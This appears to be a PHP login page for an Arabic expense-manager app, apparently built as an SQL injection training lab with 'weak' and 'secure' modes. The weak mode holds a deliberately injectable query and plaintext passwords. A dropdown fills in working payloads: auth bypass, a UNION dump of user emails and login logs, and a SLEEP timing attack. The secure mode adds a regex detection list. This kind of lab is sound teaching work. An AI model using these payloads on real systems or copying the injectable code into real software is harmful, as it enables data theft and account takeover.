<?php
session_start();
error_reporting(E_ALL);
ini_set('display_errors', 1);

// ---------- إعداد اتصال قاعدة البيانات ----------
$servername = "localhost";
$username_db = "root";
$password_db = "";
$dbname = "walletdb";

$conn = new mysqli($servername, $username_db, $password_db, $dbname);
if ($conn->connect_error) {
    die("فشل الاتصال بقاعدة البيانات: " . $conn->connect_error);
}

/* -------------------------
   دوال مساعدة
------------------------- */
function get_client_ip() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) return $_SERVER['HTTP_CLIENT_IP'];
    if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $list = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
        return trim($list[0]);
    }
    return $_SERVER['REMOTE_ADDR'] ?? 'unknown';
}

/* أنماط كشف SQLi (تعليمي فقط) */
function looks_like_sqli($input) {
    if ($input === null || $input === '') return false;
    $input = strtolower($input);
    $patterns = [
        "/\bor\b\s*\d+\s*=\s*\d+/",
        "/\bor\b\s*['\"]?1['\"]?\s*=\s*['\"]?1['\"]?/",
        "/--/",
        "/;|\/\*/",
        "/\bunion\b\s+\bselect\b/",
        "/sleep\(/",
        "/benchmark\(/",
        "/\bxp_|sp_/",
        "/\bdrop\s+table\b/",
        "/\bdelete\s+from\b/",
        "/\binsert\s+into\b/",
        "/\bupdate\s+\w+\s+set\b/",
        "/\bcreate\s+table\b/"
    ];
    foreach ($patterns as $p) {
        if (preg_match($p, $input)) return true;
    }
    return false;
}

/* رموز المحاكاة الآمنة */
function sim_tokens() {
    return [
        'SIM_SQLI',
        'SIM_INJECT',
        'SIM_UNION',
        'SIM_BREAK',
        'SIM_TEST_ATTACK'
    ];
}

/* هل يحتوي النص على أي رمز محاكاة؟ */
function contains_sim_token($input) {
    if ($input === null || $input === '') return false;
    $tokens = sim_tokens();
    foreach ($tokens as $t) {
        if (stripos($input, $t) !== false) return true;
    }
    return false;
}

/* سجل محاولة الدخول / هجوم */
function log_login_attempt($conn, $email, $user_id, $ip, $ua, $success, $mode, $reason = null) {
    $sql = "INSERT INTO login_attempts (email, user_id, ip, user_agent, success, mode, reason) VALUES (?, ?, ?, ?, ?, ?, ?)";
    $stmt = $conn->prepare($sql);
    if ($stmt) {
        $user_id_param = $user_id === null ? 0 : (int)$user_id;
        $stmt->bind_param("sississ", $email, $user_id_param, $ip, $ua, $success, $mode, $reason);
        $stmt->execute();
        $stmt->close();
    } else {
        error_log("log_login_attempt prepare failed: " . $conn->error);
    }
}

/* -------------------------
   جاهز بيانات العميل
------------------------- */
$client_ip = get_client_ip();
$client_ua = $_SERVER['HTTP_USER_AGENT'] ?? '';

$alert = '';
$message = '';
$error_msg = ''; // متغير جديد لرسائل الحظر

// تبديل وضعية الأمان (On/Off)
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['mode_action']) && !isset($_POST['login'])) {
    $action = $_POST['mode_action'] === 'on' ? 'secure' : 'weak';
    $_SESSION['mode'] = $action;
    if ($action === 'secure') $_SESSION['just_enabled_secure'] = true;
    header("Location: " . $_SERVER['PHP_SELF']);
    exit;
}
if (!empty($_SESSION['just_enabled_secure'])) {
    $alert = "🔒 تم تفعيل وضعية الأمان";
    unset($_SESSION['just_enabled_secure']);
}
$mode = isset($_SESSION['mode']) ? $_SESSION['mode'] : 'weak';

/* -------------------------
   معالجة تسجيل الدخول (مع نظام الحظر الجديد)
------------------------- */
if ($_SERVER["REQUEST_METHOD"] == "POST" && isset($_POST['login'])) {
    $email = trim($_POST['email'] ?? '');
    $password = trim($_POST['password'] ?? '');

    // ==========================================
    // 1️⃣ بداية كود الحماية (Rate Limiting)
    // ==========================================
    $max_attempts = 3;       // الحد الأقصى للمحاولات
    $ban_time = 5;           // مدة الحظر بالدقائق

    // تنظيف الإيميل للاستعلام الآمن
    $safe_email = mysqli_real_escape_string($conn, $email);

    // فحص عدد المحاولات الخاطئة في آخر 5 دقائق
    $check_sql = "SELECT COUNT(*) as failures FROM login_attempts 
                  WHERE email = '$safe_email' 
                  AND reason = 'wrong_credentials' 
                  AND created_at > (NOW() - INTERVAL $ban_time MINUTE)";
                  
    $check_result = mysqli_query($conn, $check_sql);
    $row_check = mysqli_fetch_assoc($check_result);
    $recent_failures = $row_check['failures'];

    // إذا تجاوز الحد المسموح -> منع الدخول فوراً
    if ($recent_failures >= $max_attempts) {
        $error_msg = "⛔ تم حظر الحساب مؤقتاً! <br> تجاوزت الحد المسموح من المحاولات الخاطئة. <br> يرجى الانتظار $ban_time دقائق.";
        // لن يتم تنفيذ بقية الكود في الأسفل
    } else {
        // ==========================================
        // 2️⃣ تنفيذ عملية الدخول الطبيعية (إذا لم يكن محظوراً)
        // ==========================================
        
        if ($mode === 'weak') {
            // --- إذا يحتوي أي رمز محاكاة: عرض "محاكاة اختراق" ---
            if (contains_sim_token($email) || contains_sim_token($password)) {
                // (الكود الأصلي لمحاكاة العرض)
                log_login_attempt($conn, $email, 0, $client_ip, $client_ua, 1, $mode, 'simulated_sqli_show_db');
                $users_res = $conn->query("SELECT * FROM users");
                $tx_res = $conn->query("SELECT * FROM transactions");

                echo "<!doctype html><html dir='rtl'><head><meta charset='utf-8'><title>محاكاة اختراق</title><style>body{font-family:Tahoma;padding:20px;}table{width:100%;border-collapse:collapse;margin-bottom:20px;}th,td{border:1px solid #ddd;padding:8px;text-align:right;}th{background:#eee;}</style></head><body>";
                
                if ($users_res && $users_res->num_rows > 0) {
                    echo "<h2>جدول users</h2><table><thead><tr>";
                    $first = $users_res->fetch_assoc();
                    $cols = array_keys($first);
                    foreach ($cols as $c) echo "<th>" . htmlspecialchars($c) . "</th>";
                    echo "</tr></thead><tbody><tr>";
                    foreach ($first as $v) echo "<td>" . htmlspecialchars((string)$v) . "</td>";
                    echo "</tr>";
                    while ($r = $users_res->fetch_assoc()) {
                        echo "<tr>"; foreach ($cols as $c) echo "<td>" . htmlspecialchars((string)($r[$c] ?? '')) . "</td>"; echo "</tr>";
                    }
                    echo "</tbody></table>";
                }
                echo "<a href='login.php'>عودة</a></body></html>";
                exit;
            }

            // --- الحالة العادية في الضعيف ---
            $sql = "SELECT * FROM users WHERE email='$email' AND password='$password'";
            $res = $conn->query($sql);
            
            if ($res && $res->num_rows > 0) {
                // ** دخول ناجح **
                $user = $res->fetch_assoc();
                $_SESSION['user'] = $user;

                // كود الـ Hacked Data Dump (الموجود سابقاً)
                if (isset($user['username']) && strpos($user['username'], '@') !== false) {
                    echo "<div style='background: white; padding: 40px; text-align: center; direction: ltr;'><h1 style='color: red;'>⚠ HACKED DATA DUMP ⚠</h1>";
                    $email_list = str_replace(',', '<br>', $user['username']);
                    echo "<div style='text-align: left;'><strong>[ Email List ]</strong><br>$email_list</div>";
                    echo "<br><a href='login.php'>Back to Login</a></div>";
                    exit; 
                }

                log_login_attempt($conn, $email, (int)$user['id'], $client_ip, $client_ua, 1, $mode, 'success');
                header("Location: dashboard.php");
                exit;
            } else {
                // ** دخول فاشل (ضعيف) **
                log_login_attempt($conn, $email, 0, $client_ip, $client_ua, 0, $mode, 'wrong_credentials');
                
                // حساب المحاولات المتبقية
                $attempts_made = $recent_failures + 1;
                $remaining = $max_attempts - $attempts_made;
                if ($remaining <= 0) {
                    $error_msg = "⛔ خطأ! تم حظر الحساب لمدة $ban_time دقائق.";
                } else {
                    $error_msg = "❌ بيانات الدخول غير صحيحة. (بقي لديك $remaining محاولات)";
                }
            }

        } else {
            // ---- الوضع المحمي (Secure) ----
            if (contains_sim_token($email) || contains_sim_token($password)) {
                log_login_attempt($conn, $email, 0, $client_ip, $client_ua, 0, $mode, 'sql_injection_sim_token_blocked');
                $message = "🚫 تم رصد إدخال اختبار غير مسموح وتم رفضه.";
            } elseif (looks_like_sqli($email) || looks_like_sqli($password)) {
                log_login_attempt($conn, $email, 0, $client_ip, $client_ua, 0, $mode, 'sql_injection_detected_blocked');
                $message = "🚫 تم رصد إدخال ضار وتم رفضه.";
            } else {
                // التحقق الآمن
                $stmt = $conn->prepare("SELECT * FROM users WHERE email = ? AND password = ?");
                if ($stmt) {
                    $stmt->bind_param("ss", $email, $password);
                    $stmt->execute();
                    $res = $stmt->get_result();
                    if ($res && $res->num_rows > 0) {
                        // ** دخول ناجح **
                        $user = $res->fetch_assoc();
                        $_SESSION['user'] = $user;
                        log_login_attempt($conn, $email, (int)$user['id'], $client_ip, $client_ua, 1, $mode, 'success');
                        header("Location: dashboard.php");
                        exit;
                    } else {
                        // ** دخول فاشل (محمي) **
                        log_login_attempt($conn, $email, 0, $client_ip, $client_ua, 0, $mode, 'wrong_credentials');
                        
                        // حساب المحاولات المتبقية
                        $attempts_made = $recent_failures + 1;
                        $remaining = $max_attempts - $attempts_made;
                        if ($remaining <= 0) {
                            $error_msg = "⛔ خطأ! تم حظر الحساب لمدة $ban_time دقائق.";
                        } else {
                            $error_msg = "❌ بيانات الدخول غير صحيحة. (بقي لديك $remaining محاولات)";
                        }
                    }
                    $stmt->close();
                } else {
                    $message = "حدث خطأ داخلي.";
                }
            }
        }
    }
}
?>
<!DOCTYPE html>
<html dir="rtl">
<head>
<meta charset="UTF-8">
<title>تسجيل الدخول - مدير المصاريف الذكي</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<style>
:root{--brand-1:#1a3d7c;--brand-2:#4e6eb4;--accent:#2c3e50;--success:#2ecc71;--danger:#e74c3c;--muted:#7f8c8d;--card-bg:#ffffff;}
*{box-sizing:border-box;}
body{font-family:'Segoe UI', Tahoma, Geneva, Verdana,sans-serif;background:linear-gradient(135deg,var(--brand-1),var(--brand-2));display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0;color:var(--accent);}
.wrapper{width:450px;max-width:95%;background:var(--card-bg);border-radius:16px;box-shadow:0 18px 40px rgba(20,23,55,0.18);overflow:hidden;animation:fadeIn 0.7s ease;display:flex;flex-direction:column;}
.header{padding:28px;background:linear-gradient(90deg,var(--brand-1),var(--brand-2));color:white;text-align:center;}
.header h1{margin:0;font-size:24px;}
.header p{margin:6px 0 0 0;font-size:14px;}
.mode-panel{display:flex;justify-content:space-between;padding:12px 18px;background:#f5f6fa;border-bottom:1px solid #ecf0f1;}
.mode-label{font-weight:700;padding:6px 10px;border-radius:8px;background:#ecf0f1;font-size:13px;}
.container{padding:28px;}
h2{text-align:center;margin-bottom:20px;font-weight:700;color:var(--accent);}
input{width:100%;padding:14px;margin:10px 0;border-radius:10px;border:1px solid #e6e9f2;font-size:15px;background:#fbfdff;transition:all 0.2s ease;}
input:focus{border-color:var(--brand-1);box-shadow:0 6px 20px rgba(78,84,200,0.12);outline:none;}
button{width:100%;padding:12px;border:none;border-radius:10px;font-weight:700;cursor:pointer;transition:all 0.2s ease;}
.login-btn{background:var(--accent);color:#fff;margin-top:10px;}
.register-btn{background:#2b6ea3;color:#fff;margin-top:8px;}
.on-btn{background:var(--success);color:#fff;}
.off-btn{background:var(--danger);color:#fff;}
button:hover{opacity:0.9;}
.alert{background:#e8f5ee;color:#0a6b3a;padding:12px;border-radius:10px;margin-bottom:14px;text-align:center;font-size:14px;}
.message{background:#fdecea;color:#c0392b;padding:12px;border-radius:10px;margin-bottom:14px;text-align:center;font-size:14px;}
.hint{font-size:13px;color:var(--muted);margin-top:12px;text-align:center;}
.footer{text-align:center;padding:12px;font-size:12px;color:var(--muted);border-top:1px solid #ecf0f1;}
.actions{display:flex;gap:10px;flex-direction:column;margin-top:10px;}
.actions button{width:100%;}
@keyframes fadeIn{from{opacity:0;transform:translateY(-8px);}to{opacity:1;transform:translateY(0);}}
/* تنسيق قسم أدوات الهجوم */
.attack-section { margin: 20px 0; padding-top: 15px; border-top: 1px dashed #d1d9e6; }
.attack-label { display: block; font-size: 13px; color: #6c757d; font-weight: 600; margin-bottom: 8px; }
.attack-select { width: 100%; padding: 12px 15px; font-size: 14px; color: #2c3e50; background-color: #f8f9fa; border: 2px solid #e9ecef; border-radius: 10px; cursor: pointer; outline: none; transition: all 0.3s ease; }
.attack-select:focus { border-color: #e74c3c; box-shadow: 0 0 0 3px rgba(231, 76, 60, 0.1); background-color: #fff; }
</style>
</head>
<body>
<div class="wrapper">
  <div class="header">
    <h1>مدير المصاريف الذكي</h1>
    <p>تحليلات ذكية لميزانيتك ومصرفك الشخصي</p>
  </div>

  <div class="mode-panel">
    الوضع الحالي: <span class="mode-label"><?php echo htmlspecialchars($mode === 'secure' ? 'محمي (Secure)' : 'ضعيف (Weak)'); ?></span>
    <div style="display:flex;gap:6px;">
      <form method="POST" style="margin:0;"><input type="hidden" name="mode_action" value="on"><button type="submit" class="on-btn">تفعيل الأمان</button></form>
      <form method="POST" style="margin:0;"><input type="hidden" name="mode_action" value="off"><button type="submit" class="off-btn">وضع ضعيف</button></form>
    </div>
  </div>

  <div class="container">
    <?php if ($alert): ?><div class="alert"><?php echo htmlspecialchars($alert); ?></div><?php endif; ?>
    <?php if ($message): ?><div class="message"><?php echo htmlspecialchars($message); ?></div><?php endif; ?>

    <h2>🏦 تسجيل الدخول</h2>
    
    <form method="POST">
      
      <?php if($error_msg): ?>
          <div style="background-color: #f8d7da; color: #721c24; padding: 12px; margin-bottom: 15px; border: 1px solid #f5c6cb; border-radius: 8px; text-align: center; font-weight: bold; font-size: 14px;">
              <?php echo $error_msg; ?>
          </div>
      <?php endif; ?>

      <input type="email" name="email" placeholder="البريد الإلكتروني" required>
      <input type="password" name="password" placeholder="كلمة المرور" required>

<div class="attack-section">
    <label class="attack-label">
        🧪 مختبر الاختراق (سيناريوهات عملية):
    </label>
    
    <select id="attackSelector" onchange="fillAttack()" class="attack-select">
        <option value="" disabled selected>-- اختر السيناريو --</option>
        <option value="bypass_admin">🔓 1. تجاوز الدخول (Admin Bypass)</option>
        <option value="bypass_targeted">🎯 2. استهداف الضحية (Targeted: Rand)</option>
        <option value="union_dump">🗃️ 3. سحب الإيميلات (UNION Dump)</option>
        <option value="sleep">⏳ 4. هجوم التوقيت (Time-Based DoS)</option>
        <option value="dump_logs">📜 5. سحب سجلات الدخول (System Logs)</option>
    </select>
</div>

<script>
function fillAttack() {
    var attackSelect = document.getElementById("attackSelector");
    var type = attackSelect.value;
    var emailField = document.getElementsByName("email")[0];
    var passField = document.getElementsByName("password")[0];

    emailField.value = "";
    passField.value = "12345";

    if (type === "bypass_admin") {
        emailField.value = "' OR '1'='1' #";
    }
    else if (type === "bypass_targeted") {
         emailField.value = "raind54@gmail.com' #";
    }
    else if (type === "union_dump") {
        var cardStart = '<div style=\\"background:#fff; border-radius:12px; box-shadow:0 6px 18px rgba(0,0,0,0.08); padding:20px; width:100%; text-align:left; border:1px solid #f0f2f5;\\">';
        var cardHeader = '<h3 style=\\"margin:0 0 15px 0; color:#1a73e8; font-family:sans-serif; border-bottom:2px solid #eef0f2; padding-bottom:10px; display:flex; align-items:center;\\"><span style=\\"margin-right:8px;\\">📂</span> قائمة المستخدمين (Leaked Users)</h3>';
        var listItems = "GROUP_CONCAT('<div style=\\\"padding:12px 8px; border-bottom:1px solid #f5f7f9; color:#444; font-size:14px; display:flex; align-items:center; transition:background 0.2s;\\\"> <span style=\\\"background:#e8f0fe; color:#1a73e8; padding:6px; border-radius:50%; margin-right:12px;\\\">👤</span> ', email, '</div>' SEPARATOR '')";
        emailField.value = "' UNION SELECT 1, CONCAT('" + cardStart + cardHeader + "<div style=\\\"max-height:300px; overflow-y:auto;\\\">', (" + listItems + "), '</div></div>'), 'Database Dump', '123', 0, 0 FROM users #";
    }
    else if (type === "sleep") {
        emailField.value = "' OR SLEEP(5) #";
    }
    else if (type === "dump_logs") {
        var panelStart = '<div style=\\"background:#fff; border-radius:8px; border-left:5px solid #d32f2f; width:100%; box-shadow:0 4px 12px #ccc; text-align:left;\\">';
        var panelHeader = '<div style=\\"background:#ffebee; padding:10px; color:#c62828; font-weight:bold; border-bottom:1px solid #ffcdd2;\\">🛡️ All Login History (Max View)</div>';
        var scrollBox = '<div style=\\"max-height:400px; overflow-y:auto;\\">';
        var rowHTML = "CONCAT('<div style=\\\"padding:8px; border-bottom:1px solid #eee; display:flex; justify-content:space-between; align-items:center;\\\"><div><span style=\\\"color:#888; font-size:10px;\\\">', t.created_at, '</span><br><b style=\\\"font-size:12px;\\\">', t.email, '</b></div><b style=\\\"font-size:10px; color:', IF(t.reason='success', 'green', 'red'), '\\\">', t.reason, '</b></div>')";
        var logRows = "SELECT GROUP_CONCAT(" + rowHTML + " SEPARATOR '') FROM (SELECT * FROM login_attempts WHERE email NOT LIKE '%''%' ORDER BY id DESC LIMIT 25) as t";
        emailField.value = "-1' UNION SELECT 1, CONCAT('" + panelStart + panelHeader + scrollBox + "', (" + logRows + "), '</div></div>'), 'Security Monitor', '123', 0, 0 FROM users #";
    }
}
</script>
       <div class="actions">
        <button type="submit" name="login" class="login-btn">دخول</button>
        <button type="button" class="register-btn" onclick="location.href='register.php'">إنشاء حساب جديد</button>
      </div>
    </form>
   
  </div>

  <div class="footer">
    &copy; <?php echo date('Y'); ?> مدير المصاريف الذكي. جميع الحقوق محفوظة.
  </div>
</div>
</body>
</html>